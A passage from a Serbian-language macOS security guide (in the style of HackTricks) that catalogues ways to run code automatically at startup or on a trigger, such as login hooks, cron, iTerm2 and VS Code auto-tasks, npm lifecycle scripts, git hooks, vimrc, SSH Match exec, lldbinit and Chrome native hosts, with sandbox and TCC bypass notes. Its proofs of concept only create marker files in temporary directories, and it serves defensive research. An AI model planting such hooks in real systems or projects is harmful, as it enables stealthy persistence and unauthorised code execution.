#### <span class="translation-source-anchor" id="location-6"></span>Lokacija

- Morate biti u mogućnosti da izvršite nešto poput `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo`цирано у `~/Library/Preferences/com.apple.loginwindow.plist`

Zastareli su, ali mogu da se koriste za izvršavanje komandi kada se korisnik prijavi.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Ova postavka se čuva u `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Da biste je izbrisali:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Ona za root korisnika čuva se u **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Uslovno zaobilaženje sandboxa

> [!TIP]
> Ovde možete pronaći početne lokacije korisne za **zaobilaženje sandboxa** , koje vam omogućavaju da jednostavno izvršite nešto tako što ćete to **upisati u datoteku** i **računati na ne baš uobičajene uslove** , poput instaliranih specifičnih **programa, „neuobičajenih“ radnji korisnika** ili okruženja.

### Cron

**Opis**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Međutim, morate biti u mogućnosti da izvršite binarnu datoteku `crontab`
  - Ili morate biti root korisnik
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Lokacija

- **`/usr/lib/cron/tabs/`**
  - Za direktan pristup upisu neophodan je root. Root nije potreban ako možete da izvršite `crontab <file>`
  - **Okidač**: Raspored u instaliranom crontab-u. `at` i `periodic` su zasebni mehanizmi opisani u nastavku.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Opis i iskorišćavanje

Izlistajte cron zadatke **trenutnog korisnika** pomoću:

```bash
crontab -l
```

launchd plist sistemskog cron demona sadrži stavku `QueueDirectories` za `/usr/lib/cron/tabs`; tu se čuvaju instalirani korisnički crontab-ovi. Za pregled crontab-ova drugih korisnika potrebna su root ovlašćenja:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Na nalogu namenjenom za jednokratnu upotrebu, korisnički cron unos koji samo upisuje oznaku može se instalirati pomoću `crontab` i ukloniti nakon što ga uočite. Pokretanje `crontab <file>` **zamenjuje ceo postojeći crontab naloga**, zato ga sačuvajte i vratite ako nalog nije namenjen za jednokratnu upotrebu:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Uputstvo: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Korisno za zaobilaženje sandbox-a: [✅](https://emojipedia.org/check-mark-button)
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 je ranije imao odobrene TCC dozvole

#### <span class="translation-source-anchor" id="locations-2"></span>Lokacije

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Okidač**: Pokrenite iTerm2 sa odgovarajućom Python API skriptom u toj fascikli
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Okidač**: Pokrenite iTerm2; AppleScript kuka za pokretanje opisana je zasebno
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Okidač**: Kreirajte sesiju sa profilom čija komanda ili početni tekst poziva payload

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Opis i iskorišćavanje

[Aktuelni vodič za iTerm2 Python API](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) opisuje automatsko pokretanje skripti **Python** u fascikli `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. U njemu se ne navodi da se proizvoljna izvršna datoteka `.sh` u toj fascikli pokreće. Za nalog namenjen za jednokratnu upotrebu, sačuvajte ovo kao `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

[Aktuelni vodič za iTerm2 AppleScript](https://iterm2.com/documentation-scripting.html) zasebno opisuje `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, sa rezervnom opcijom za zastarelu lokaciju `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` kada moderna fascikla ne postoji. AppleScript koji samo upisuje oznaku je:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Ovi primeri skripti provereni su u dokumentaciji za iTerm2, ali nisu pokretani u aktivnoj radnoj sesiji. Nakon testiranja na nalogu namenjenom za jednokratnu upotrebu, uklonite probnu skriptu i `/tmp/ht-iterm-autolaunch-marker` ili `/tmp/iterm2-autolaunchscpt`, u zavisnosti od slučaja.

Podešavanja iTerm2-a u datoteci **`~/Library/Preferences/com.googlecode.iterm2.plist`** mogu da navedu komandu profila ili početni tekst. Ovaj drugi se unosi u sesiju; izvršavanje zavisi od toga da li ga shell tumači. [Dokumentacija iTerm2 profila](https://iterm2.com/documentation-preferences-profiles-general.html) opisuje komandu koja se pokreće pri kreiranju nove sesije sa tim profilom.

Ovo podešavanje može se konfigurisati u iTerm2 podešavanjima:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

A komanda se odražava u podešavanjima:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Radi bezbedne procene, pregledajte izabrani profil u podešavanjima aplikacije iTerm2 ili pročitajte kopiju njegove datoteke sa podešavanjima. Promena stavke `Initial Text` u aktivnom profilu uticala bi na sesije korisnika, zato na istraživačkom Mac računaru nije promenjeno nijedno podešavanje.

### xbar

Opis: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Međutim, xbar mora biti instaliran
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - Zahteva dozvole za pristupačnost

#### <span class="translation-source-anchor" id="location-8"></span>Lokacija

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Okidač**: Kada se xbar pokrene

#### <span class="translation-source-anchor" id="description-1"></span>Opis

Ako je instaliran popularni program [**xbar**](https://github.com/matryer/xbar), moguće je napisati shell skriptu u direktorijumu **`~/Library/Application\ Support/xbar/plugins/`** , koja će se izvršiti kada se xbar pokrene:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Opis**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Međutim, Hammerspoon mora biti instaliran
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - Zahteva dozvole za pristupačnost

#### <span class="translation-source-anchor" id="location-9"></span>Lokacija

- **`~/.hammerspoon/init.lua`**
  - **Okidač**: Kada se Hammerspoon pokrene

#### <span class="translation-source-anchor" id="description-2"></span>Opis

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) služi kao platforma za automatizaciju sistema **macOS**, a za svoj rad koristi **jezik za skriptovanje LUA** . Značajno je to što podržava integraciju celokupnog koda AppleScript-a i izvršavanje shell skripti, čime znatno proširuje svoje mogućnosti skriptovanja.<sup>[[13]](#references)</sup>

Aplikacija traži jednu datoteku, `~/.hammerspoon/init.lua`, i kada se pokrene, izvršava skriptu.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali BetterTouchTool mora biti instaliran
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - Zahteva dozvole za automatizaciju prečica i pristupačnost

#### <span class="translation-source-anchor" id="location-10"></span>Lokacija

- Datoteka skripte koja je **već navedena** u omogućenoj BetterTouchTool postavci ili konfiguracija te postavke u fascikli `~/Library/Application Support/BetterTouchTool/`. Tačna putanja do skripte zavisi od načina na koji je postavka konfigurisana.

[Referenca za radnje aplikacije BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) opisuje radnje za shell skripte i komande u pozadini. Konfigurisani događaj sa tastature, miša, dodira, vidžeta ili neki drugi događaj mora da se desi dok je odgovarajuća postavka aktivna; [vodič za njene okidače](https://docs.folivora.ai/docs/configuration/new-trigger/) prikazuje ovo povezivanje. Nasumična datoteka u fascikli za podršku aplikacije nije okidač. Već konfigurisana radnja koja učitava spoljašnju skriptu u koju može da se upisuje predstavlja užu metu za napad upisom koji dovodi do izvršavanja. Kod se izvršava pod korisničkim nalogom aplikacije BetterTouchTool, uz ograničenja stvarnih macOS dozvola koje su joj dodeljene. BetterTouchTool nije bio prisutan u fascikli `/Applications` na istraživačkom Mac računaru, pa nijedna postavka nije lokalno menjana niti izvršavana.

### Alfred

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali Alfred mora biti instaliran
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - Zahteva dozvole za automatizaciju, pristupačnost, pa čak i pristup celom disku

#### <span class="translation-source-anchor" id="location-11"></span>Lokacija

- Skripta ili datoteka koja je **već navedena** u instaliranom Alfred toku rada ili taj tok rada u korisnikovoj konfigurisanoj fascikli `Alfred.alfredpreferences`. Fascikla sa podešavanjima može biti sinhronizovana i nema jednu univerzalnu, fiksnu putanju.

[Alfredov vodič za tokove rada](https://www.alfredapp.com/help/workflows/) opisuje preduslov za Powerpack i instalaciju putem korisničkog interfejsa. Aktivira se interventni taster, ključna reč ili neki drugi konfigurisani okidač instaliranog toka rada; [Alfredov primer interventnog tastera](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) prikazuje radnju skripte. [Alfredova referenca za okruženje](https://www.alfredapp.com/help/workflows/script-environment-variables/) izlaže izabranu putanju do podešavanja kao `alfred_preferences`. Prebacivanje neregistrovane datoteke toka rada u proizvoljnu fasciklu ne dokazuje da će ona biti instalirana ili pokrenuta. Код се извршава као пријављени корисник Алфреда, уз његова стварна macOS овлашћења. Алфред није био присутан у `/Applications` на истраживачком Mac рачунару, па је ова путања процењена само на основу документације.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Raycast Script Commands и освежавање екстензија

- **Циљ уписа:** Извршна скрипта у директоријуму који је **већ додат** у оквиру Raycast Settings → Script Commands. Raycast не скенира произвољно новокреиране директоријуме. [Raycast водич за Script Commands](https://manual.raycast.com/script-commands) описује регистрацију директоријума.
- **Покретање и идентитет:** Корисник покреће индексирану команду, позива је подешена пречица или резервна опција, или Raycast освежава `inline` скрипту према подешеном `@raycast.refreshTime`. Скрипта се покреће као пријављени корисник Raycast-а преко његовог интерпретатора. [Референца за метаподатке у изворном пројекту](https://github.com/raycast/script-commands#metadata) ограничава аутоматско освежавање на inline команде, а [Raycast манифест екстензија](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) засебно подржава `interval` за инсталиране команде екстензија `no-view` или `menu-bar`. Само додавање обичне скриптне команде не заказује њено покретање.

За привремени налог са регистрованим директоријумом скрипти, скрипта која само прави ознаку је:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Сачувајте је у регистрованом директоријуму, учините извршном и сачекајте да је Raycast освежи. Затим уклоните ту датотеку и `/tmp/ht-raycast-refresh-marker`. Raycast није пронађен под уобичајеним именом `/Applications` на истраживачком Mac рачунару, па је ово поткрепљено документацијом и није локално покренуто. Приступачност, аутоматизација и дозволе за датотеке и даље зависе од захтева за дозволу у macOS-у.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Аутоматски задаци радног простора у Visual Studio Code-у

- **Циљ уписа:** `.vscode/tasks.json` унутар радног простора који ће корисник отворити.
- **Покретање:** Отварање тог радног простора у VS Code-у, али само ако је фасцикла поуздана **и** ако су аутоматски задаци дозвољени. У непоузданом радном простору аутоматски задаци се никада не покрећу; подразумевана поставка тражи потврду корисника пре првог аутоматског покретања. [Документација о задацима у VS Code-у](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) и [документација о поверењу у радни простор](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) описују оба услова.
- **Идентитет извршавања:** Налог корисника VS Code-а, преко конфигурисаног процеса задатка. Ово је извршавање специфично за апликацију, а не перзистенција при пријављивању.

У **новом, привременом радном простору** додајте овај задатак који само прави ознаку у `.vscode/tasks.json`:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Када отворите поуздан радни простор и дозволите аутоматске задатке, проверите да ли постоји `.autostart-task-ran`. Уклоните ставку задатка и ознаку да бисте очистили радни простор. **Ово је проверено у односу на Microsoft документацију и инсталирани пакет VS Code 1.139.1; није покренуто у активној радној сесији.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Изворни хостови за размену порука у Chrome-у

- **Циљ уписа:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` за тренутног корисника или `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` за све кориснике (потребна су администраторска овлашћења за упис). Chromium и Chrome for Testing користе различите директоријуме; погледајте [табелу актуелних путања за Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Окидач:** Инсталирано проширење за Chrome са дозволом `nativeMessaging` позива `chrome.runtime.connectNative()` или `chrome.runtime.sendNativeMessage()` користећи тачан назив хоста из манифеста. Chrome затим покреће извршну датотеку хоста. Само отварање Chrome-а не извршава произвољан нови изворни хост; прављење манифеста без проширења које га позива не ради ништа. [Водич за изворну размену порука у Chrome-у](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) описује ово руковање.
- **Идентитет извршавања:** Налог корисника Chrome-а. У манифесту мора да буде наведена апсолутна путања до извршне датотеке и да се изричито дозволи порекло проширења које је позива.

У привременом налогу прегледача са пробним проширењем, следећи пар датотека показује везу између уписивања и извршавања. Назив датотеке манифеста мора да одговара његовом `name`, а `TEST_EXTENSION_ID` треба заменити стварним ID-ом тог проширења:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Сачувајте овај JSON као `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. Извршна датотека која само уписује маркер, наведена у пољу `path` манифеста, може да садржи:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Када пробно проширење позове `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` из свог сервисног радника или странице проширења, маркер потврђује да је хост покренут. Овај минимални хост не имплементира Chrome-ов протокол одговора са префиксом дужине, па проширење може да пријави грешку у размени порука након уписивања маркера. Уклоните пробни манифест, хост и маркер ради чишћења. На macOS 26.5.2 апликација Chrome и оба директоријума манифеста били су присутни; **активни профил Chrome-а није мењан нити коришћен**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Команде за догађаје тастера у Karabiner-Elements-у

- **Циљ уписивања:** `~/.config/karabiner/karabiner.json` у налогу у ком је Karabiner-Elements инсталиран и покренут. [Водич за локацију датотеке у Karabiner-у](https://karabiner-elements.pqrs.org/docs/json/location/) наводи да апликација надгледа ову датотеку и поново је учитава након уписивања. JSON датотеке у `assets/complex_modifications` само су унапред подешене конфигурације које се могу увести; само уписивање датотеке тамо не активира правило.
- **Окидач:** Конфигурисани догађај тастера након активирања правила. Референца [`to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) описује извршавање команди. Ово није извршавање кода при пријављивању или при сваком уписивању датотеке.
- **Идентитет извршавања:** Пријављени корисник који покреће кориснички процес апликације Karabiner. Дозволе саме апликације и сваки TCC приступ зависе од апликације и верзије.

За привремени пробни налог додајте овај објекат правила у низ `complex_modifications.rules` изабраног профила у датотеци `karabiner.json`, а остатак профила оставите непромењен. Притисните F18 да направите безопасан маркер, па уклоните ово правило и маркер. Избором тастера F18 избегава се замена уобичајеног тастера за куцање:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements није био инсталиран у `/Applications` на пробној машини са macOS 26.5.2, тако да је ово PoC заснован на документацији, а не резултат локалног покретања.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Git куке у локалном репозиторијуму

- **Циљ уписивања:** Извршна кука, као што је `<repo>/.git/hooks/post-checkout`. Ако је `core.hooksPath` већ подешен, уместо тога користите тај конфигурисани директоријум. Кука предата у репозиторијум као обична праћена изворна датотека не инсталира се аутоматски у клонирану копију.
- **Окидач:** Одговарајућа Git операција. На пример, `post-checkout` се покреће након `git checkout` или `git switch`, а може да се покрене и након клонирања или креирања радног стабла. [Git-ова референца за куке](https://git-scm.com/docs/githooks) наводи догађаје и захтев да датотека има укључен бит за извршавање; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) мења директоријум у ком се траже куке.
- **Идентитет извршавања:** Налог који покреће Git. Кука може да се изврши само ако актер има дозволу за упис у ефективни директоријум кука репозиторијума и ако корисник касније изврши одговарајућу Git операцију.

Овај PoC који само уписује маркер прави потпуно привремени репозиторијум, инсталира једну куку и пребацује се на другу грану. Успешно је извршен помоћу Apple Git 2.50.1 на macOS 26.5.2:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Скрипте животног циклуса npm-а у пројекту

- **Циљ уписа:** Мапа `scripts` у датотеци `package.json` пројекта у који може да се уписује, или у инсталираном пакету зависности чију ће скрипту животног циклуса корисник покренути. Ово је кука у развојном процесу, а не извршавање при отварању директоријума.
- **Окидач и идентитет:** Наредна команда `npm install` или `npm ci`, ако су скрипте животног циклуса дозвољене, покреће `preinstall`, `install` и `postinstall` у име корисника који је покренуо npm. И обична команда `npm run <name>` покреће одговарајуће скрипте `pre<name>` и `post<name>`. [Референца за животни циклус npm-а](https://docs.npmjs.com/cli/v11/using-npm/scripts) наводи догађаје; опција [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) може да спречи покретање скрипти животног циклуса при инсталацији. Подешавања верзије и смерница могу да промене шта је дозвољено, зато проверите верзију npm-а на циљном систему.

Овај PoC који исписује само ознаку покренут је помоћу локалног npm-а у привременом, празном директоријуму. Не преузима зависности нити мења корисников пројекат:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Ово се разликује од Python датотека за покретање интерпретера: npm мора да обави одговарајућу радњу инсталације или покретања, док Python код у `site` може да се учита при уобичајеном покретању интерпретера. Општи циљеви у датотеци `Makefile` и дефиниције задатака за изградњу такође захтевају да корисник или већ конфигурисана алатка позове тај циљ; они нису засебни путеви за аутоматско покретање оперативног система.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Конфигурација за покретање Vim-а

- **Циљ уписа:** `~/.vimrc` за корисника који ће покренути Vim (или друга датотека за покретање коју одређује редослед иницијализације Vim-а). [Референца за покретање Vim-а](https://vimhelp.org/starting.txt.html) описује датотеку и замене `VIMINIT`/`EXINIT`.
- **Окидач:** Накнадно уобичајено покретање Vim-а које учитава ову конфигурацију. Vim-ова опција `-u NONE` заобилази корисничку vimrc датотеку. Ово је извршавање специфично за уређивач, а не окидач за пријављивање у оперативни систем.
- **Идентитет извршавања:** Налог корисника Vim-а.

Следећи изоловани PoC покренут је помоћу датотеке `/usr/bin/vim` у macOS-у; не уписује стварна Vim подешавања нити отворене документе:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim има засебну путању за корисничку конфигурацију, `$XDG_CONFIG_HOME/nvim/init.lua` или `init.vim`, а учитава и скрипте из својих извршних директоријума `plugin/` према [документацији о покретању](https://neovim.io/doc/user/starting/). Neovim није био инсталиран на тестној машини са macOS-ом 26.5.2, па ова варијанта тамо није покренута.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Команде у конфигурацији SSH клијента

- **Циљ уписа:** `~/.ssh/config` или друга датотека коју она већ укључује. Ово је конфигурациона датотека **клијента** ; одвојена је од датотеке на страни сервера `~/.ssh/rc` описане у наставку.
- **Окидач:** Одговарајуће покретање команде `ssh`. `Match exec` покреће локалну команду док клијент обрађује конфигурацију, чак и за `ssh -G`, која исписује конфигурацију без повезивања. `ProxyCommand` се покреће када клијент успоставља одговарајућу везу. `LocalCommand` се покреће тек након успешног повезивања и захтева `PermitLocalCommand yes` (подразумевана вредност је `no`). Ове команде имају различито време покретања и предуслове; сам упис их не извршава. Погледајте изворну [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5) документацију.
- **Идентитет извршавања:** Локални корисник који покреће `ssh`. Потребни су одговарајући хост, применљива конфигурациона датотека и, ако је потребно, веза. Опција `ssh -F` може да изабере другу конфигурациону датотеку.

Овај PoC који исписује само ознаку покренут је помоћу Apple-овог SSH клијента у macOS-у 26.5.2. Опција `-G` испитује `Match exec` без успостављања мрежне везе и без читања стварне SSH конфигурације корисника:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Датотеке за иницијализацију програма за отклањање грешака

- **Upišite odredište:** `~/.lldbinit` ili datoteku specifičnu za aplikaciju višeg prioriteta, kao što je `~/.lldbinit-lldb`. LLDB učitava jednu datoteku pri pokretanju debagera. Datoteka `.lldbinit` u trenutnom direktorijumu se **ne** izvršava podrazumevano; korisnik mora da omogući `target.load-cwd-lldbinit` ili prosledi `--local-lldbinit`. Pogledajte [priručnik za LLDB](https://lldb.llvm.org/man/lldb.html).
- **Okidač i identitet:** Korisnik pokreće LLDB bez opcije `--no-lldbinit`; komande se izvršavaju kao taj korisnik. Samo otvaranje projekta ne znači da će se izvršiti datoteka projekta `.lldbinit`.

Sledeći test, koji koristi samo oznake, izvršen je u LLDB-u na macOS-u 26.5.2, uz izolovan početni direktorijum i radni direktorijum:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Za **GDB**, [dokumentacija o pokretanju projekta](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) navodi `$HOME/Library/Preferences/gdb/gdbinit`, a zatim `~/.gdbinit` na macOS-u. Na datoteku `.gdbinit` u trenutnom direktorijumu primenjuje se [bezbedna putanja za automatsko učitavanje](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), dok `-nx`/`-nh` sprečavaju učitavanje inicijalizacionih datoteka. GDB nije bio instaliran na testnom Mac računaru, pa ova varijanta nije lokalno testirana.

### SSHRC

Opis: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali SSH mora biti omogućen i korišćen
- Zaobilaženje TCC-a: [✅](https://emojipedia.org/check-mark-button)
  - SSH koristi pristup sa punim pristupom disku (FDA)

#### <span class="translation-source-anchor" id="location-12"></span>Lokacija

- **`~/.ssh/rc`**
  - **Okidač**: Prijava putem SSH-a
- **`/etc/ssh/sshrc`**
  - Potreban je root pristup
  - **Okidač**: Prijava putem SSH-a

> [!CAUTION]
> Da biste uključili SSH, potreban je pun pristup disku:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Opis i eksploatacija

Podrazumevano, osim ako je u `/etc/ssh/sshd_config` navedeno `PermitUserRC no`, kada se korisnik **prijavi putem SSH-a** , izvršavaju se skripte **`/etc/ssh/sshrc`** i **`~/.ssh/rc`** će biti izvršena.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Stavke za prijavu**

Opis: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali morate da izvršite `osascript` sa argumentima
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Lokacije

- **Registrovana pomoćna aplikacija za stavke pri prijavi:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (uobičajena lokacija u paketu aplikacije).
  - **Okidač:** Registracija može odmah da pokrene pomoćnu aplikaciju; ona se zatim pokreće i pri narednim prijavama korisnika, uz odobrenje.
- **Registrovani agent/servis u paketu:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` ili `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Okidač:** Odobreni agent može da se pokrene pri registraciji i narednim prijavama; odobreni servis se pokreće pri podizanju sistema. Za servis je potrebno odobrenje administratora.

#### <span class="translation-source-anchor" id="description-3"></span>Opis

U **System Settings → General → Login Items & Extensions** korisnici mogu da pregledaju stavke za prijavu i stavke koje rade u pozadini. macOS 13 i novije verzije pružaju [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) za registraciju stavki za prijavu, agenata za pokretanje i servisa za pokretanje koji su uključeni u paket aplikacije. Ponašanje metode [`register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) razlikuje se u zavisnosti od tipa i stanja odobrenja. **Upisivanje pomoćne aplikacije u paket aplikacije nije dovoljno za registraciju nove stavke za prijavu.** S druge strane, ako je izvršna datoteka već registrovane pomoćne aplikacije upisiva, njena izmena može da utiče na sledeće pokretanje bez nove registracije; najpre proverite stvarnu putanju i provere potpisa koda.

Sledeći postupak omogućava samo čitanje i pretragu pomoćnih aplikacija u paketima na Mac računaru; ne registruje ih niti pokreće:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

